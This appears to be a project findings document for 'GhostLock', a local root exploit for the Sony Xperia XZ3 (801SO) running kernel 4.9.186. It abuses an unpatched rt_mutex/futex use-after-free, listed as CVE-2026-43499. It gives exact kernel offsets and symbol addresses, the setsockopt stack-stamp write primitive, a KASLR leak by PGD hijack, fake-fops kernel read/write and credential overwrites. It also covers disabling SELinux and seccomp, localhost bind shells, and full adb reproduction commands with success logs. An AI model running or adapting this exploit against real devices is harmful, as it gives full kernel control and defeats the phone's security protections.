# Xperia XZ3 (SoftBank 801SO) — GhostLock 4.9 port: analysis and verification results

Last updated: 2026-12-21
Target: `801SO` / build `52.1.D.0.382` / kernel `4.9.186-perf+` / aarch64
Input: `artifacts/boot/boot_X-FLASH-ALL-B6B5.sin`
(SHA-256 `5b7411e543bd3ffac87acca855020d9009ad5293876d25cbbc34ea0f5d67ed50`, 67,112,448 B)

**Final result: temporary root + APatch/KernelPatch integration + Android app achieved**
- Verified temporary root and KASLR slide changes across multiple reboots
- App (`com.ghostlock.xz3`) one-shot runs KASLR leak → root →
  `kernelpatch.ko` load → `apd sepolicy --magisk --live` → `apd uid-listener`
- `/system/bin/kp -c id` → `uid=0(root) context=u:r:magisk:s0`
- 5 consecutive reboot tests (300 s dwell each) passed with no spontaneous reboots (5/5)
- Root/APatch disappear on reboot; the KASLR slide also changes
- Binary used: `build/ghostlock64c` (32-bit compat userspace / 64-bit kernel offsets)

[English](FINDINGS.md) | [Japanese](FINDINGS.ja.md)

## Table of contents

1. [Kernel identity](#1-kernel-identity)
2. [CVE-2026-43499 patch check](#2-cve-2026-43499-patch-check)
3. [Kernel structure layouts](#3-kernel-structure-layouts)
4. [Key symbols (link-time addresses)](#4-key-symbols-link-time-addresses)
5. [On-device checks](#5-on-device-checks)
6. [Final exploit design](#6-final-exploit-design)
7. [On-device verification log (success example)](#7-on-device-verification-log-success-example)
8. [Reproduction commands](#8-reproduction-commands)
9. [Important implementation fixes](#9-important-implementation-fixes)
10. [Implementation and cleanup status](#10-implementation-and-cleanup-status)
11. [File layout](#11-file-layout)
12. [APatch / KernelPatch 4.9 integration](#12-apatch--kernelpatch-49-integration)
13. [Stability, re-run, and app hardening](#13-stability-re-run-and-app-hardening)

---

## 1. Kernel identity

| Item | Value |
|---|---|
| uname -r | `4.9.186-perf+` |
| uname -m | `aarch64` |
| /proc/version | `Linux version 4.9.186-perf+ (BuildUser@BuildHost) (gcc 4.9.x 20150123 (prerelease)) #1 SMP PREEMPT Mon Oct 5 21:20:47 2020` |
| SIN container | tar (`boot.cms` + `boot.000`) |
| bootimg | ANDROID! v1, page=4096, kernel=14,964,193 B, ramdisk=11,981,125 B |
| kernel | Image after gzip decompression: 37,827,072 B |
| arm64 Image header | text_offset=0x80000, image_size=0x2828000, flags=0xa |
| appended DTB | 3,188,760 B (Sony multi-DTB, 11 concatenated) |
| Link base | `0xffffff8008080000` (`_text`) |
| `_stext` | `0xffffff8008081000` |
| kallsyms | 148,586 symbols restored (`vmlinux-to-elf`) |

### Multi-DTB (11 entries)
| # | size | model |
|---|---|---|
| 00 | 0x952ae | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v2.1)** |
| 01 | 0x94161 | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v1)** |
| 02 | 0x952f8 | Sony Mobile Communications. **Akatsuki-SBM(SDM845 v2)** |
| 03–09 | — | Qualcomm reference (APQ8016/DB820c/MSM8996/SDM845 v1,v2,v2.1/MSM8916) |
| 10 | 0xad | Empty |

- The first three are for this device: `compatible = "somc,akatsuki-sbm", "qcom,sdm845", "qcom,mtp"`
- `qcom,msm-id = 0x141 0x02 0x01` / `qcom,board-id = 0x08 0x00`
- `/memory/reg` is zero-filled and written by the bootloader at runtime.
  The reserved-memory layout indicates DRAM base `0x80000000`.
- 4 GB RAM configuration (`ramoops@ffc00000` is the largest reserved region).

### Key kernel config (`artifacts/kernel/kernel.config`)
- `CONFIG_THREAD_INFO_IN_TASK=y`
- `CONFIG_SLUB=y`, `CONFIG_SLUB_DEBUG` off, `CONFIG_SLAB_FREELIST_RANDOM` off
- `CONFIG_RT_MUTEXES=y`, `CONFIG_DEBUG_RT_MUTEXES` off
- `CONFIG_DEBUG_CREDENTIALS` off, `CONFIG_DEBUG_SPINLOCK` off
- `CONFIG_RANDOMIZE_BASE=y`, `CONFIG_DEBUG_RODATA=y`
- `CONFIG_ARM64_VA_BITS=39`, `CONFIG_ARM64_4K_PAGES=y`
- `CONFIG_ARM64_PAN=y`, `CONFIG_COMPAT=y`
- `CONFIG_ASHMEM=y`, `CONFIG_ION=y`, `CONFIG_CONFIGFS_FS=y`
- `CONFIG_USER_NS` off
- `CONFIG_KALLSYMS_ALL=y`, `CONFIG_IKCONFIG_PROC=y`
- `CONFIG_PANIC_ON_OOPS` off (`PANIC_ON_OOPS_VALUE=0`)

---

## 2. CVE-2026-43499 patch check

`remove_waiter` @ `0xffffff800810b620`:

```asm
0xb644: mrs  x24, sp_el0            ; current
0xb648: add  x23, x24, #0x8f4       ; &current->pi_lock
0xb66c: str  xzr, [x24, #0x910]     ; current->pi_blocked_on = NULL
0xb718: mrs  x5, sp_el0             ; rt_mutex_adjust_prio_chain(..., current)
```

The patched version passes `waiter->task`; this kernel assumes `current`.
→ **The CVE-2026-43499 primitive is present unpatched** (2020 build).

---

## 3. Kernel structure layouts

### task_struct (confirmed by disassembly)
| Field | offset | Evidence |
|---|---|---|
| `state` | 0x50 | `show_state_filter` |
| `usage` | **0x60** | `rt_mutex_adjust_prio_chain` atomic dec/inc (`add x2,x19,#0x60` → `__put_task_struct` at 0) |
| `prio` | 0xa0 | `rt_mutex_adjust_prio_chain`: `ldr w0,[x19,#0xa0]` |
| `static_prio` | 0xa4 | Adjacent layout |
| `normal_prio` | 0xa8 | `rt_mutex_getprio` |
| `tasks` | 0x578 | `show_state_filter` `container_of`; `init_task+0x578` next/prev are valid pointers |
| `pid` area | 0x5c8 | `commit_creds` proc connector path |
| `real_cred` / `cred` | 0x830 / 0x838 | `commit_creds` `BUG_ON(task->cred != old)` |
| `comm` | 0x840 | `__get_task_comm` `strncpy(..., task+0x840, ...)` |
| `signal` | 0x870 | `__put_task_struct` sigcnt |
| `sighand` | 0x878 | `do_send_sig_info` (siglock = sighand+0x808) |
| `pi_lock` | 0x8f4 | `task_blocks_on_rt_mutex` / `rt_mutex_adjust_pi` |
| `pi_waiters` (rb_root) | 0x900 | `rt_mutex_getprio` / `rt_mutex_enqueue_pi` |
| `pi_waiters_leftmost` | 0x908 | Same as above |
| `pi_blocked_on` | 0x910 | `task_blocks_on_rt_mutex` / `rt_mutex_adjust_pi` |

Additional confirmation: `init_sighand = init_task+0xf00`, `init_signals = init_task+0x1728`
→ `sizeof(struct task_struct) = 0xf00`

> Note: the earlier `usage = 0x614` in the initial notes was wrong. Because
> `CONFIG_THREAD_INFO_IN_TASK=y`, `thread_info` is embedded at the start of
> `task_struct`, and `usage` is at `+0x60`. On device, not seeding `+0x60`
> caused a crash in `__put_task_struct(fake task)`.

### struct cred
`prepare_kernel_cred` does `memcpy(new, old, 0xa8)` → **sizeof(cred) = 0xa8**
- `usage` 0x00 / `uid` 0x04 / `gid` 0x08 / `suid` 0x0c / `sgid` 0x10 / `euid` 0x14 / `egid` 0x18 / `fsuid` 0x1c / `fsgid` 0x20 / `securebits` 0x24
- `cap_inheritable` 0x28 / `cap_permitted` 0x30 / `cap_effective` 0x38 / `cap_bset` 0x40 / `cap_ambient` 0x48
- With `CONFIG_DEBUG_CREDENTIALS` off, the engine's `CRED_UID_OFF=0x04` / `CRED_CAPS_OFF=0x28` work as-is

### struct rt_mutex (matches arm64 constants in gl_arch.h)
| Field | offset |
|---|---|
| `wait_lock` | 0x00 |
| `waiters` (rb_root) | 0x08 |
| `leftmost` | 0x10 |
| `owner` | 0x18 |

### struct rt_mutex_waiter (matches arm64 constants in gl_arch.h)
| Field | offset |
|---|---|
| `tree_entry` (rb_node) | 0x00 (parent_color), 0x08 (right), 0x10 (left) |
| `pi_tree_entry` (rb_node) | 0x18, 0x20, 0x28 |
| `task` | 0x30 |
| `lock` | 0x38 |
| `prio` | 0x40 |
| `deadline` | 0x48 |
| **size** | **0x50** |

> Note: `CONFIG_DEBUG_RT_MUTEXES` is off. `+0x48` is `deadline`, not `ww_ctx`
> (`rt_mutex_adjust_prio_chain` writes from `task+0x4c8` to `waiter+0x48`).
> The engine's `RTW_SIZE=0x48` does not stamp `deadline`, but the kernel
> overwrites it before `rt_mutex_enqueue`, so it works in practice.

### futex_wait_requeue_pi stack layout (important)
`futex_wait_requeue_pi.constprop.17` @ `0xffffff800813b0f8`:
- frame: `0x1a0`
- `futex_q q`: `x29+0x128`
- **`rt_mutex_waiter rt_waiter`: `x29+0xd8`** (size 0x50)
- `hrtimer_sleeper`: `x29+0x90`
- `key2`: `x29+0x78`

32-bit compat process futex syscall path:
- `compat_sys_futex` frame `0x90` → `do_futex` frame `0x140` → `futex_wait_requeue_pi` frame `0x1a0`
- `x29 = S - 0x90 - 0x140 - 0x1a0 = S - 0x370`
- waiter = `x29 + 0xd8 = S - 0x298` (range `S-0x298 .. S-0x248`)

---

## 4. Key symbols (link-time addresses)

| Symbol | Address |
|---|---|
| `init_task` | `0xffffff800a221900` |
| `init_cred` | `0xffffff800a22fcd0` |
| `selinux_enforcing` | `0xffffff800a491000` |
| `commit_creds` | `0xffffff80080c8a34` |
| `prepare_kernel_cred` | `0xffffff80080c8fb8` |
| `kallsyms_lookup_name` | `0xffffff8008145108` |
| `ashmem_fops` | `0xffffff80093311f8` |
| `ashmem_fops.unlocked_ioctl` | `0xffffff8009331240` (`ashmem_ioctl`) |
| `ashmem_fops.compat_ioctl` | `0xffffff8009331248` (`compat_ashmem_ioctl`) |
| `ashmem_misc` | `0xffffff800a337228` |
| `ashmem_misc.fops` | `0xffffff800a337238` |
| `ashmem_open` | `0xffffff8008b52678` |
| `ashmem_release` | `0xffffff8008b52518` |
| `ashmem_ioctl` | `0xffffff8008b52d00` |
| `ashmem_mmap` | `0xffffff8008b526fc` |
| `configfs_read_file` | `0xffffff8008280854` |
| `configfs_write_file` | `0xffffff8008280c54` |
| `remove_waiter` | `0xffffff800810b620` |
| `rt_mutex_adjust_prio_chain` | `0xffffff800810b080` |
| `rt_mutex_adjust_pi` | `0xffffff800810b814` |
| `rt_mutex_wait_proxy_lock` | `0xffffff800810b9d4` |
| `rt_mutex_start_proxy_lock` | `0xffffff800810b908` |
| `rt_mutex_cleanup_proxy_lock` | `0xffffff800810ba5c` |
| `compat_sys_setsockopt` | `0xffffff8008e41d90` |
| `compat_ip_setsockopt` | `0xffffff8008e9648c` |
| `compat_mc_setsockopt` | `0xffffff8008e40508` |
| `ip_setsockopt` | `0xffffff8008e9640c` |
| `do_ip_setsockopt.isra.13` | `0xffffff8008e9563c` |

Symbol list: `artifacts/kernel/kallsyms.json` (148,586 entries)

---

## 5. On-device checks

| Item | Result |
|---|---|
| `ro.product.device` | `801SO` |
| fingerprint | `Sony/801SO/801SO:10/52.1.D.0.382/052001D000038200726438165:user/release-keys` |
| incremental | `052001D000038200726438165` |
| CPU cores | 8 |
| Seccomp (shell) | 0 |
| `/dev/ashmem` | Present (0666) |
| `/dev/ion` | Present (0644 root:system) |
| `/sys/kernel/config` | Not mounted (empty, mkdir fails) |
| `perf_event_paranoid` | **3** (perf unavailable) |
| `kptr_restrict`/`dmesg`/`iomem`/`kallsyms`/device-tree | Permission denied |
| SELinux | Enforcing at boot; temporarily permissive during setup, restored to Enforcing after APatch setup |
| CTR_EL0 | `0x84448004` (DminLine=4 → 64 B cache line) |
| pagemap PFN | 0 (hidden) |

### mm_struct cache
- `mm_alloc` does `memset(mm, 0, 0x350)` → `sizeof(mm_struct)=0x350`
- `kmem_cache_create("mm_struct", 0x350, 0, 0x04042000, NULL)`
  (`SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT`)
- HWCACHE_ALIGN(64 B) → object size `ALIGN(0x350,0x40)=0x380`
- `SLUB`, `SLUB_DEBUG` off, `nr_cpu_ids=8`, `slub_max_order=3`
  → `min_objects=4*(fls(8)+1)=20` → **order 3 (32 KB), 36 objects**
- Profile: `mm_obj_size=0x380`, `mm_slab_shift=15`, `mm_objs=36`

### Linear-map (direct map) randomization
- With `CONFIG_RANDOMIZE_BASE=y`, `memstart_offset_seed` shifts DRAM placement by
  `PAGE_OFFSET + k*1GB` (up to 256 GB).
- Observed mm/task objects appear at `0xffffffd4...` to `0xfffffff...`.
- The mm search window was expanded to `0x3f00000000` (252 GB).
- `heap_ptr()` must also allow addresses below `0xffffffff00000000` in dmap mode.

---

## 6. Final exploit design

### 6.1 Binary
`build/ghostlock64c`:
- 32-bit ARM userspace (`armv7a-linux-androideabi28`, static)
- `-DGL_ARCH_ARM64` assumes 64-bit kernel structures
- `STAMP_COMPAT=1` (removes the 4-byte gap from 264 → 260 bytes)

### 6.2 Stamp (UAF write) path
To trigger `rt_mutex_adjust_prio_chain`, overwrite the stale waiter on the waiter
thread's kernel stack with the kernel stack copy made by `setsockopt`.

**IPv4 TCP (`method 2`) compat path:**

```text
compat_sys_setsockopt              frame 0x70
└─ compat_sock_common_setsockopt   frame 0x10
   └─ compat_tcp_setsockopt        frame 0x10
      └─ inet_csk_compat_setsockopt frame 0x10
         └─ compat_ip_setsockopt    frame 0x30
            └─ compat_mc_setsockopt frame 0x80
               └─ ip_setsockopt     frame 0x40
                  └─ do_ip_setsockopt frame 0x1a0, buffer = x29+0x90 = entry-0x110
```

Total `D = 0x70+0x10+0x10+0x10+0x30+0x80+0x40+0x110 = 0x2a0`.
The kernel buffer starts at `S-0x2a0`, and the waiter is at `S-0x298` → **buffer offset 8**.

- IPv4 UDP (`method 0`) has `D=0x290` (8 bytes short)
- IPv6 dgram (`method 4`) has `D=0x280` (even shorter)
- `STAMP_COMPAT` removes the 4-byte gap in compat `group_source_req`, reconstructing
  the 264-byte 64-bit layout from a 260-byte input
- Final settings: `stamp_method=2`, `stamp_offset=8` baked into the XZ3 profile
  (the old `GHOSTLOCK_STAMP_METHOD` / `GHOSTLOCK_STAMP_OFFSET` debug overrides were removed)

### 6.3 Fake objects and write primitive
Controlled page (32 KB slab page) contents:
- `0x010`: L1 block descriptor `0x80000F51` (VA `0x80000000` → phys `0x80000000`, 1 GB, normal WB)
- `0x100`: fake `rt_mutex` (`wait_lock=0`, `waiters=0x140`, `leftmost=0x140`, `owner=0`)
- `0x140`: fake waiter (`parent_color=1`, `task=PI_TASK`, `lock=page+0x100`, `prio=0`)
- `0x200`: fake fops
- `0x400`: fake task (usage seeded at `task_usage_off=0x60`)

Stale waiter payload:
- `parent_color = value` (value to write)
- `rb_right = 0`
- `rb_left = target` (write destination)
- `task = PI_TASK` (`init_task`)
- `lock = g_fake_lock`
- `prio = 0x7fffffff`

In the `rb_erase` left-child-only case:
```text
*(rb_left) = parent_color    // write value to target
parent->rb_right = rb_left   // target at page_base+8 (witness)
```

**owner=0 is important**: on this kernel, setting the fake task as
`rt_mutex.owner` crashed in the owner-handling path of
`rt_mutex_adjust_prio_chain`. With `owner=0`, it performs dequeue/enqueue
(arbitrary write) and then exits safely.
→ baked into the profile as `exploit.lock_no_owner=1` (the old
`GHOSTLOCK_LOCK_NOOWNER` override was removed)

### 6.4 KASLR slide leak (pgd hijack method)
Overwriting `random_table[boot_id].data` via a direct-map alias was rejected
because linear-map randomization makes precomputing the address difficult.

Final procedure:
1. `prepare_reclaimed_page()` frees and reallocates mm_struct slabs and obtains
   the controlled page `page_base`
2. Fork live child B and leak `B->mm` via futex hash-collision timing (252 GB window)
3. ptrace-stop B → CONT, then block it in the kernel with
   `write(dp[1], 0x81331240, 8)` to a full pipe
4. Set `target = B_mm + 0x48` (`mm->pgd`) and `parent_color = page_base`, then run
   the stamp → `*(B_mm+0x48) = page_base` swaps B's PGD to the controlled page
5. When the parent drains the pipe, B's `copy_from_user(0x81331240)` goes through
   the fake PGD and reads phys `0x81331240` (= `ashmem_fops+0x48` = runtime pointer
   to `ashmem_ioctl`)
6. B remains blocked in the kernel with a large `write()` (larger than pipe capacity)
   after leaking, so it never returns to userspace with the fake PGD and runs `exit_mmap()`
7. The parent reads the first 8 bytes from the pipe and computes
   `slide = leaked - 0xffffff8008b52d00`

### 6.4.1 One-shot execution
When `--leak-only` is not specified (e.g. `--kbase --no-shell`):
1. Parent forks a dedicated child for the KASLR stage
2. Child runs `run_kbase_stage()` and returns the slide to the parent via a pipe
3. Child stays alive holding its threads and B (stdout/stderr redirected to `/dev/null`)
4. Parent re-execs itself with
   `execv("/proc/self/exe", ["--slide", slide, ...])`
5. Root stage runs in a clean process image

This keeps KASLR-stage threads/futex state and child processes out of the root stage.

Physical address mapping:
- `image_base` link `0xffffff8008080000` → phys `0x80080000`
- `ashmem_fops+0x48` link `0xffffff8009331240` → phys `0x81331240`

### 6.5 Full root
1. Relocate all profile addresses using the leaked slide
2. Overwrite `ASHMEM_MISC_FOPS` (`ashmem_misc+0x10`) with `g_fake_fops` using the same stamp primitive
3. Open `/dev/ashmem` and establish kernel read/write via fake fops'
   `configfs_read_file` / `configfs_write_file`
4. Repair unused fake fops slots (`0x50` compat_ioctl, `0x08` llseek) with real values
5. Validate `init_task.comm == "swapper"` and `init_task.tasks` consistency
6. Walk the task list by `comm` to find the current task (`heap_ptr` allows the whole dmap range)
7. Rewrite cred uid/gid/caps to 0/full and set `selinux_enforcing=0`
8. Fork a root daemon to hold root; install `/sbin/su` and start bind shells

---

## 7. On-device verification log (success example)

```text
[*] using forced kaslr slide 0x4200000
[*] stamp method 2 of 7, ipv4 stream, level 0, proven
[+] child mm 0xffffffd500388700, addr-first 4-word key, hashsize 2048
[+] controlled page ...
[*] requeue returned -1, errno 110
[*] probe 0, waiter at 8 of 264, prio 139
[*] probe 0 survived, witness 29
[+] fops overwritten, stamp offset 8
[+] kernel read and write live
[*] fops slot 0x50 restored to 0xffffff800cd53260
[*] fops slot 0x8 restored to 0xffffff800cd52b28
[+] uid 0 with all capabilities
[*] write 0 to 0xffffff800e691000
[+] selinux permissive
[+] su at /sbin/su
[+] root ready, daemon pid 7065
```

Verification:
```text
$ adb shell /sbin/su -c id
uid=0(root) gid=0(root) groups=0(root),1004(input),1007(log),...
```

While the root daemon is running:
- `/sbin/su -> /data/local/tmp/su`
- bind shell: `127.0.0.1:9999`
- raw shell: `127.0.0.1:9060`

> `pm disable com.amazon...` was not applied (0/2) because those packages are not
> for XZ3, but it does not affect root acquisition or operation.

---

## 8. Reproduction commands

```bash
./app/build-native.sh
# or
make NDK=/path/to/android-ndk compat

adb push build/ghostlock64c /data/local/tmp/ghostlock64c
adb shell chmod 755 /data/local/tmp/ghostlock64c
```

### One-shot root (no env vars required; recommended)
```bash
adb shell "timeout -s KILL 130 /data/local/tmp/ghostlock64c --kbase --no-shell"
```

Verify:
```bash
adb shell /sbin/su -c id
# uid=0(root) ...
```

### APatch / KernelPatch integrated one-shot (CLI)
```bash
adb push app/assets/kernelpatch.ko /data/local/tmp/kernelpatch.ko
adb push app/assets/apd /data/local/tmp/apd
adb push app/assets/busybox /data/local/tmp/busybox
adb shell "timeout -s KILL 155 /data/local/tmp/ghostlock64c --kbase --apatch --no-shell"
# Verify
adb shell /system/bin/kp -c "id; cat /proc/self/attr/current"
# uid=0(root) ... context=u:r:magisk:s0
```

See [`../app/README.md`](../app/README.md) for building and running the app.

### KASLR slide only (optional)
```bash
adb shell "timeout -s KILL 105 /data/local/tmp/ghostlock64c --kbase --leak-only"
```

### Root with a previously leaked slide (optional)
```bash
adb shell "timeout -s KILL 115 /data/local/tmp/ghostlock64c --slide <slide> --no-shell"
```

### Notes
- Root disappears on reboot; the KASLR slide also changes
- The one-shot KASLR child process and leak child B remain waiting until reboot
- Closing `ssh` from the host with a host-side `timeout` can leave device-side processes running; use device-side `timeout -s KILL`

---

## 9. Important implementation fixes

| Item | Details |
|---|---|
| `task_usage_off` | `0x60` (`CONFIG_THREAD_INFO_IN_TASK=y`), added to profile |
| `lock_no_owner` (profile) | fake rt_mutex `owner=0`; avoids owner-path crash |
| `heap_ptr()` dmap expansion | allows addresses below `0xffffffff00000000` when `g_dmap_mode` is set |
| `STAMP_COMPAT` | reconstructs 264-byte kernel layout from 260-byte 32-bit compat input |
| stamp_method=2 / stamp_offset=8 | matches IPv4 TCP stack depth `0x2a0`; baked into profile |
| one-shot exec | KASLR child + `execv("/proc/self/exe")` for a clean root stage |
| leak child B retention | blocks in kernel write larger than pipe capacity to avoid `exit_mmap` with fake PGD |
| 252 GB mm window | handles linear-map shift from `memstart_offset_seed` |
| `--kbase` / `--slide` | external slide injection and pgd hijack stage |

Earlier debug environment variables (`GHOSTLOCK_STAMP_*`, `GHOSTLOCK_STATE`,
`GHOSTLOCK_LOCK_NOOWNER`, `GHOSTLOCK_MM`, `GHOSTLOCK_PGD_TEST`,
`GHOSTLOCK_PGD_NOTRIGGER`) were removed from the final package.
Only internal `GHOSTLOCK_KBASE_CHILD` and app-provided
`GHOSTLOCK_KPATCH` / `GHOSTLOCK_APD` / `GHOSTLOCK_BUSYBOX` remain.

---

## 10. Implementation and cleanup status

1. Integration into GhostLock app profile and distribution scripts (done)
2. Separation of diagnostic env vars / code from normal paths (done)
3. One-shot stability improvements and continuous on-device verification (done)
4. APatch / KernelPatch 4.9 integration (done)
5. App UI (MD2 Dark), auto retry, re-run idempotency (done)
6. Unified build script (`app/build-all.ps1`) and vendored KernelPatch diff (done)

---

## 11. File layout

```text
.
├── src/                          # GhostLock 4.9 engine
│   └── devices/akatsuki.h        # XZ3 profile
├── app/                          # Android app / build scripts / assets
│   ├── build-all.ps1             # Unified build
│   ├── build-native.sh           # libghostlock.so build
│   ├── build-kernelpatch.sh      # kernelpatch.ko build
│   ├── fetch-apatch.ps1          # APatch fetch
│   ├── kernelpatch/              # KernelPatch 4.9 diff, compat, config
│   ├── res/                      # MD2 Dark resources
│   └── src/com/ghostlock/xz3/    # MainActivity / UI classes
├── xz3/
│   ├── README.md
│   ├── FINDINGS.md
│   ├── stability-test.sh
│   ├── tools/                    # Analysis / verification sources
│   └── artifacts/                # Large analysis files (gitignored)
│       ├── boot/
│       └── kernel/
└── THIRD_PARTY_NOTICES.md
```

`artifacts/` is not tracked by Git; it can be regenerated from `boot_X-FLASH-ALL-B6B5.sin`.

---

## 12. APatch / KernelPatch 4.9 integration

### Kernel source and module build
- `sjllls/android_kernel_sony_sdm845` branch `stock-import` = **4.9.186**
- Applied XZ3 IKCONFIG `.config`; compile-time offset checks for `task_struct` / `cred` all matched
- Minimal `hello.ko` insmod succeeded (vermagic `4.9.186-perf+ SMP preempt mod_unload modversions aarch64`)
- Built `kernelpatch.ko` with KernelPatch `0.13.9` (`d4c88d6`) + OPPO 4.9 compatibility patches
- OPPO-specific `gd6.ko` / `gd4.ko` are not needed on XZ3

### 4.9 fixes
- Removed forced `CONFIG_CONSTRUCTORS` / `CONFIG_FTRACE_MCOUNT_RECORD` from OPPO patches
  to match XZ3's `struct module` layout (0x380 / exit@0x300)
- Because `sys_call_table` is read-only, `probe_kernel_write` returned `-EFAULT`;
  switched to fixmap writes using `__set_fixmap` (resolved via kallsyms) and `kimage_voffset`

### Integrated one-shot
`ghostlock64c --kbase --apatch --no-shell`:
1. KASLR leak (isolated child) → `execv` self with `--slide`
2. Full root
3. `finit_module` `/data/local/tmp/kernelpatch.ko`
4. Deploy `/data/local/tmp/apd` to `/data/adb/apd`
5. `/data/adb/apd sepolicy --magisk --live`
6. Start `/data/adb/apd uid-listener`

### App process (Seccomp=2 / untrusted_app) handling
- Because `/dev/ashmem` is denied by SELinux, use four independent fake lock/waiter pairs on the
  controlled page and zero the 4 bytes of `selinux_enforcing` one byte at a time with four UAF writes
- Then open `/dev/ashmem` to establish kernel R/W
- Clear `task_struct->seccomp` (+0x8d8) and TIF_SECCOMP (bit 11) to allow `finit_module`

### On-device verification
- One-shot execution from the app (`com.ghostlock.xz3`) succeeded (exit=0)
- `/system/bin/kp -c id` → `uid=0(root) gid=0(root) context=u:r:magisk:s0`
- APatch Manager (`me.bmax.apatch`) recognized as trusted manager
- Initial testing observed one spontaneous reboot minutes after app execution. It was attributed to
  LMK/OOM killing the KASLR child → `exit_mmap` with fake PGD, so the following were added:
  - `oom_score_adj=-1000` for KASLR child / B / apd listener
  - Restore `ashmem_misc.fops` to the real `ashmem_fops` on APatch success and do not leave a GhostLock daemon
  - Increase mm_struct leak probes to 32768 and remove long wide-space brute force hangs
- The fixed build stayed stable for 5+ minutes with `oom_score_adj=-1000` verified

---

## 13. Stability, re-run, and app hardening

### Implementation
- **Auto retry**: helper kbase stage retries up to 3 times. Stopped live child is safely reaped only on
  failures before the PGD overwrite. App retries up to 2 times on `exit=2` (kbase failure).
- **Re-run idempotency**: skip `finit_module` if `kernelpatch` is already loaded. Detect existing
  `/data/adb/apd uid-listener` from `/proc/*/cmdline` to avoid duplicates, reapply `oom_score_adj=-1000`,
  and wait for `/system/bin/kp` to appear.
- **App UX**: show attempt count and final result in status; hold `PARTIAL_WAKE_LOCK` and
  `FLAG_KEEP_SCREEN_ON` while running; prevent double execution; success/failure toasts.
- **Debug cleanup**: removed diagnostic env vars and unused functions; zero build warnings.
- **Fallback**: on APatch failure, restore `ashmem_misc.fops` and exit `7`; fall back to keeping a
  GhostLock daemon only if restore fails.
- **Continuous test**: added `xz3/stability-test.sh` (reboot → one-shot → checks → dwell, repeated).

### On-device verification (stage 1 complete)
- APatch failure fallback (`GHOSTLOCK_KPATCH=/nonexistent`): APatch failure, fops restored, no daemon, no reboot
- Two consecutive one-shots without reboot (idempotency): second run detected `kernelpatch already loaded` /
  `uid-listener already running pid 20852` and exited `0`
- Auto retry: observed kbase attempt 1 fail mm leak, then attempt 2 succeed
- Screen-off / sleep transition during execution: `exit=0`
- Additional hardening:
  - Raised kbase child/B credentials to root and moved all threads from the app cgroup to the root cgroup
    (verified kbase/B/apd survive `am force-stop com.ghostlock.xz3`)
  - Added `SOCK_CLOEXEC` to `root_listener` / shell listeners and closed fds before apd exec
    (fixed second-run `EADDRINUSE` caused by apd inheriting an abstract Unix socket)
  - Added `onNewIntent` support for autorun intents delivered to an existing activity

### SELinux Enforcing restoration (2026-12-22)
- `apd uid-listener` is started in `u:r:magisk:s0` (context written to `/proc/self/attr/current`)
  after `apd sepolicy --magisk --live`; a sync pipe waits for the listener context transition and
  `execv` completion before the parent restores Enforcing
- After `ashmem_misc.fops` is restored, `selinux_enforcing` is written back to `1` via kernel R/W
  and read back; failure leaves Permissive and logs a warning
- Verified on a clean Enforcing boot:
  - one-shot `exit=0`; logs: `apatch: uid-listener context u:r:magisk:s0`,
    `selinux enforcing restored`
  - `getenforce` -> `Enforcing`
  - `/system/bin/kp -c "id; cat /proc/self/attr/current"` -> `uid=0(root)`, `u:r:magisk:s0`
  - `apd` context -> `u:r:magisk:s0`; APatch module list works
  - APatch Manager root process exits normally (`System.exit status: 0`) under Enforcing
  - A second one-shot under Enforcing clears permissive via UAF, reuses existing listener,
    and restores Enforcing again (`exit=0`)
- The GhostLock root-only path (without `--apatch`) still keeps SELinux Permissive for its daemon.

### Soft reboot stability: setsid isolation for fake-PGD children (2026-12-22)
- Symptom: APatch Manager "Soft reboot" (`/data/adb/apd soft-reboot`, which runs framework `stop`/`start`)
  crashed in `kswapd0` at `page_lock_anon_vma_read` / `down_read_trylock` with a corrupted
  `anon_vma->root` pointer, then panicked and rebooted.
- Cause: the one-shot kbase child and its pinned live child B were forked from the app helper and
  inherited the app's session/process group. Framework teardown killed them; B still had its fake
  PGD (`mm->pgd = page_base`), so `exit_mmap()` freed the fake PGD slab page and corrupted memory
  later reclaimed by anon_vma/rmap paths.
- Fix: call `setsid()` in the one-shot kbase child (before `run_kbase_stage()`) and in child B
  before it blocks in `write()`, detaching both from the app's session/process group.
- Verified on device: after one-shot, `/proc/<kbase>/stat` and `/proc/<B>/stat` show their own
  session/pgrp; two consecutive `/data/adb/apd soft-reboot` runs kept uptime continuous,
  `getenforce` stayed Enforcing, `kp -c id` stayed `uid=0`/`u:r:magisk:s0`, and kbase child, B,
  and `apd` remained alive with no kswapd panic.

### init_cred credential swap + usage pin (Sesame-inspired, 2026-12-24)
- Profile adds `address.init_cred = 0xffffff800a22fcd0` (link-time; relocated by the KASLR slide).
- Before rooting pinned children, `init_cred->usage` is read (4) and pinned to `0x40000000` via kernel R/W.
- `root_task_by_pid()` swaps `task->real_cred` and `task->cred` to `init_cred` in one 16-byte write
  and reads both back; if the pin/swap fails it falls back to the existing in-place credential patch.
- Verified on device:
  - logs: `init_cred usage pinned 0x00000004 -> 0x40000000`,
    `pid <kbase> credentials swapped to init_cred`, `pid <B> credentials swapped to init_cred`
  - `getenforce=Enforcing`, `kp -c id` -> `uid=0`, `u:r:magisk:s0`
  - `/data/adb/apd module list` works; kbase child, B, and apd survive
  - `/data/adb/apd soft-reboot` keeps uptime continuous, Enforcing, `kp`, and all processes alive

### Stage labels and safe failure policy (Sesame-inspired, 2026-12-24)
- Stage logs: `kbase.prepare` / `kbase.mm_leak` / `kbase.pgd_hijack` / `kbase.leak`,
  `root.reclaim` / `root.krw` / `root.cred` / `root.apatch` / `root.restore`.
- `run_kbase_stage()` returns `1` success, `0` pre-PGD failure, `2` post-PGD failure.
  - Pre-PGD failures may kill/reap B.
  - Post-PGD failures never kill B: the one-shot child sends `GL_SLIDE_BAD`, holds itself and B alive,
    and the parent returns `exit=8` (no retry). The app shows "Reboot required" and warns not to force-stop.
- Fatal reclaim holds call `hold_reclaim()` and log
  `holding the reclaim in this helper; normal reboot required (do not force-stop)`.
- App watchdog: if helper output is idle for 180s, logs a recovery warning without killing the helper.
- Verified on device: one-shot `exit=0` with stage logs, `init_cred` swap, Enforcing, `kp -c id`;
  `/data/adb/apd soft-reboot` kept uptime continuous, Enforcing, `kp`, and all pinned processes alive.

### On-device verification (stage 2 complete)
- APatch Manager: recognizes `KernelPatch 0.13.9`; root process exits normally
  - KernelPatch LKM `kp_commit_su()` now clears both `TIF_SECCOMP` and `seccomp.mode`
    (fixes APatch Manager's libsu RootServerMain dying with SIGSYS on `setgid`)
